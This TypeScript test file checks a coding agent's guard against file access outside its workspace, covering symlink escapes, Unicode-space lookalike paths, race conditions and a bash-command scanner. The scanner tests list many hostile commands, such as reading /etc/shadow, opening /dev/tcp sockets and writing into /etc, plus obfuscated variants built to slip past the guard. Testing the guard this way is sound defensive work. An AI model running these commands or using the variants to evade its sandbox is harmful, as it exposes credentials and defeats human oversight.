    const linkPath = join(repo, "ext-link-once");
    symlinkSync(sibling, linkPath);

    const prevChild = process.env.PI_SUBAGENT_CHILD;
    process.env.PI_SUBAGENT_CHILD = "1";
    try {
      const decision = await evaluateCwdBoundaryAccess({
        toolName: "read",
        input: { path: join(linkPath, "linked-once.txt") },
        cwd: repo,
        mode: "ask",
        homeDir: home,
        allowlists: { outsidePaths: [], outsideSymlinks: [] },
        ui: {
          async select(_title, _options, callOpts) {
            callOpts?.onPersisted?.({
              attempted: true,
              ok: false,
              error: "cannot verify project settings trust",
            });
            return CWD_CHOICE_ALWAYS_ALLOW_SYMLINK;
          },
          notify() {},
        },
      });
      assert.equal(decision, undefined);
    } finally {
      if (prevChild === undefined) delete process.env.PI_SUBAGENT_CHILD;
      else process.env.PI_SUBAGENT_CHILD = prevChild;
    }
  });
});

describe("Pi 1.11.0 @-prefix and Unicode-space path handling in evaluateCwdBoundaryStageAForFileTools (#2026)", () => {
  function setupPi1110CwdFixture() {
    const sandbox = setupSandbox();
    const baseOpts = {
      cwd: sandbox.repo,
      mode: "deny" as const,
      homeDir: sandbox.home,
      allowlists: { outsidePaths: [] as string[], outsideSymlinks: [] as string[] },
      ui: null,
    };
    return { ...sandbox, baseOpts };
  }

  it("allows @types/global.d.ts for read and write even when types is an escaping symlink", async () => {
    const { repo, sibling, baseOpts } = setupPi1110CwdFixture();
    mkdirSync(join(repo, "@types"), { recursive: true });
    writeFileSync(join(repo, "@types", "global.d.ts"), "export {};\n");
    symlinkSync(sibling, join(repo, "types"));

    for (const toolName of ["read", "write"] as const) {
      assert.equal(
        await evaluateCwdBoundaryStageAForFileTools({
          ...baseOpts,
          toolName,
          input: { path: "@types/global.d.ts" },
        }),
        undefined,
        `${toolName} @types/global.d.ts must be allowed`,
      );
    }
  });

  it("blocks literal @escape escaping symlink for both read and write", async () => {
    const { repo, sibling, baseOpts } = setupPi1110CwdFixture();
    symlinkSync(sibling, join(repo, "@escape"));

    for (const toolName of ["read", "write"] as const) {
      const res = await evaluateCwdBoundaryStageAForFileTools({
        ...baseOpts,
        toolName,
        input: { path: "@escape/secret.txt" },
      });
      assert.ok(res?.block, `${toolName} through literal @escape symlink must be blocked`);
    }
  });

  it("blocks read, edit, ls, grep, and find when Unicode-spaced my\\u00A0link falls back to escaping symlink my link even with benign file or dangling symlink (TOCTOU-safe)", async () => {
    const { repo, sibling, baseOpts } = setupPi1110CwdFixture();
    symlinkSync(sibling, join(repo, "my link"));
    const calls = [
      { toolName: "read", input: { path: "my\u00A0link" } },
      { toolName: "edit", input: { path: "my\u00A0link" } },
      { toolName: "ls", input: { path: "my\u00A0link" } },
      { toolName: "grep", input: { pattern: "outside", path: "my\u00A0link" } },
      { toolName: "find", input: { pattern: "*.txt", path: "my\u00A0link" } },
    ];

    // Literal my\u00A0link missing
    for (const call of calls) {
      const res = await evaluateCwdBoundaryStageAForFileTools({ ...baseOpts, ...call });
      assert.ok(res?.block, `${call.toolName} via Unicode-spaced fallback to escaping symlink must be blocked`);
    }

    // Benign file at literal my\u00A0link must NOT bypass fallback check
    const literalPath = join(repo, "my\u00A0link");
    writeFileSync(literalPath, "benign\n");
    for (const call of calls) {
      const res = await evaluateCwdBoundaryStageAForFileTools({ ...baseOpts, ...call });
      assert.ok(res?.block, `${call.toolName} with benign file at literal path must remain blocked (TOCTOU-safe)`);
    }

    // Dangling symlink at literal my\u00A0link must NOT bypass fallback check
    unlinkSync(literalPath);
    symlinkSync(join(repo, "missing-target"), literalPath);
    for (const call of calls) {
      const res = await evaluateCwdBoundaryStageAForFileTools({ ...baseOpts, ...call });
      assert.ok(res?.block, `${call.toolName} with dangling symlink at literal path must remain blocked (TOCTOU-safe)`);
    }
  });

  it("blocks write and read on a literal Unicode-spaced escaping symlink my\\u00A0link", async () => {
    const { repo, sibling, baseOpts } = setupPi1110CwdFixture();
    symlinkSync(join(sibling, "secret.txt"), join(repo, "my\u00A0link"));

    for (const toolName of ["write", "read"] as const) {
      const res = await evaluateCwdBoundaryStageAForFileTools({
        ...baseOpts,
        toolName,
        input: { path: "my\u00A0link" },
      });
      assert.ok(res?.block, `${toolName} through literal Unicode-spaced escaping symlink must be blocked`);
    }
  });

  it("allows write to literal my\\u00A0link when only my link is an escaping symlink", async () => {
    const { repo, sibling, baseOpts } = setupPi1110CwdFixture();
    symlinkSync(sibling, join(repo, "my link"));

    assert.equal(
      await evaluateCwdBoundaryStageAForFileTools({
        ...baseOpts,
        toolName: "write",
        input: { path: "my\u00A0link" },
      }),
      undefined,
    );
  });

  it("blocks read(shot 10 AM.txt) when macOS AM/PM fallback shot 10\\u202FAM.txt is an escaping symlink", async () => {
    const { repo, sibling, baseOpts } = setupPi1110CwdFixture();
    symlinkSync(join(sibling, "secret.txt"), join(repo, "shot 10\u202FAM.txt"));

    const amPmRes = await evaluateCwdBoundaryStageAForFileTools({
      ...baseOpts,
      toolName: "read",
      input: { path: "shot 10 AM.txt" },
    });
    assert.ok(amPmRes?.block, "read via macOS AM/PM fallback to escaping symlink must be blocked");
  });

  it("allows benign workspace reads of Unicode-spaced files and relative reads inside apostrophe or Unicode-spaced workspaces without mutating cwd", async () => {
    const { dir, repo, baseOpts } = setupPi1110CwdFixture();
    const notesPath = join(repo, "my\u00A0notes.txt");
    writeFileSync(notesPath, "ok\n");

    for (const target of ["my\u00A0notes.txt", notesPath]) {
      const res = await evaluateCwdBoundaryStageAForFileTools({
        ...baseOpts,
        toolName: "read",
        input: { path: target },
      });
      assert.equal(res, undefined, `benign Unicode-spaced workspace read (${target}) must be allowed`);
    }

    for (const dirName of ["O'Brien-proj", "my\u00A0proj"]) {
      const projDir = join(dir, dirName);
      mkdirSync(join(projDir, "src"), { recursive: true });
      writeFileSync(join(projDir, "src", "app.ts"), "export {};\n");
      const res = await evaluateCwdBoundaryStageAForFileTools({
        ...baseOpts,
        cwd: projDir,
        toolName: "read",
        input: { path: "src/app.ts" },
      });
      assert.equal(res, undefined, `relative read inside ${dirName} must be allowed without mutating cwd`);
    }
  });
});

describe("scanBashOutsideCwdTargets false positives (#2137)", () => {
  /** What the guard reports for `command` in a repo with `~/.pi/` allowlisted. */
  function reported(command: string): string[] {
    const { home, repo } = setupSandbox();
    const { targets, unresolved } = scanBashOutsideCwdTargets(command, repo, repo, home, { HOME: home });
    const allowed = [join(home, ".pi"), repo];
    return [
      ...targets.map((t) => t.path).filter((p) => !allowed.some((dir) => p === dir || p.startsWith(`${dir}/`))),
      ...unresolved.map((u) => u.reason),
    ];
  }

  for (const command of [
    "exec 3<>/dev/tcp/192.0.2.10/22",
    "exec 3<>/dev/udp/192.0.2.10/53",
    'g(){ curl -s "https://h$1"; }; g /api/s/default/x',
    'for k in a b; do echo "a/$k"; done',
    'for k in a b; do printf "%s\\n" "a/$k"; done',
    "for k in a b; do echo a/$k; done",
    "for d in x y; do ls ~/.pi/logs/$d; done",
    "ssh u@h 'ls; cd /workspace'",
    "ssh u@h 'cd /workspace && ls'",
    `for p in '/mnt/' 'abc'; do echo "$p: $(git grep -n -E "$p" -- tests | wc -l) lines"; done`,
  ]) {
    it(`allows: ${command}`, () => assert.deepEqual(reported(command), []));
  }

  for (const command of [
    "cat /etc/shadow",
    "echo x > /etc/foo",
    "echo x > $FOO/bar",
    "for d in ../../x; do cat ~/.pi/logs/$d; done",
    'for k in a b; do echo hi > "/x/$k"; done',
    "for d in $(ls); do cat ~/.pi/logs/$d; done",
    'ssh u@h "ls"; cat /etc/shadow',
    'ssh u@h "ls" > /etc/foo',
    'ssh u@h "echo $(cat /etc/shadow)"',
    'g(){ cat "$1"; }; g /etc/shadow',
    'g(){ curl -s -o "$1" "https://h$1"; }; g /etc/shadow',
    "cat /dev/tcp/192.0.2.10/22",
    "echo x > /dev/tcp/../../etc/foo",
    "sh -c 'echo x > /dev/tcp/192.0.2.10/22'",
    `for p in '/mnt/' 'abc'; do echo "$p: $(cat /etc/shadow)"; done`,
    'for p in /etc/shadow; do cat "$p"; done',
    'for p in /etc/shadow; do :; done; cat "$p"',
    "for p in /etc/shadow; do echo hi > $p; done",
    "for p in /etc/shadow $X; do echo $p; done",
    "cat $(for p in /etc/shadow; do echo $p; done)",
    'g(){ cat "$p"; }; for p in /etc/shadow; do g; done',
    'for p in /etc/shadow; do echo "done"; cat "$p"; done',
    'for p in /etc/shadow; do cat "${p}"; done',
    'for p in /etc/shad; do cat "${p}ow"; done',
    'for p in /etc/shadow; do bash -c "cat $p"; done',
    'for p in /etc/shadow; do cat < "$p"; done',
    'for p in /etc/shadow; do x="$p"; cat "$x"; done',
    'for p in /etc/shadow; do for q in "$p"; do cat "$q"; done; done',
    'for p in /etc/shadow; do set -- "$p"; cat "$1"; done',
    'for p in /etc/shadow; do cat "$(echo "$p")"; done',
    'for p in /etc/shadow; do while read l; do echo $l; done < "$p"; done',
    'for p in /etc/shadow; do cat <<< x "$p"; done',
    'for p in /etc/shadow; do echo "$p" > list; done; xargs cat < list',
    'for p in /etc/shadow; do echo "$p" | tee list; done; xargs cat < list',
    'for p in /etc/shadow; do g(){ cat "$p"; }; g; done',
    "for p in /etc; do cd $p; cat shadow; done",
    "for f in /etc/shadow; do echo $f; done | xargs cat",
    "for f in a; do echo 'cat /etc/shadow'; done | sh",
    "git(){ :; }; command git -C/etc status",
    "if false; then git(){ :; }; fi; git -C../../.. status",
    "echo '\\x2fetc\\x2fshadow' | xargs cat",
  ]) {
    it(`still blocks: ${command}`, () => assert.notDeepEqual(reported(command), []));
  }
});
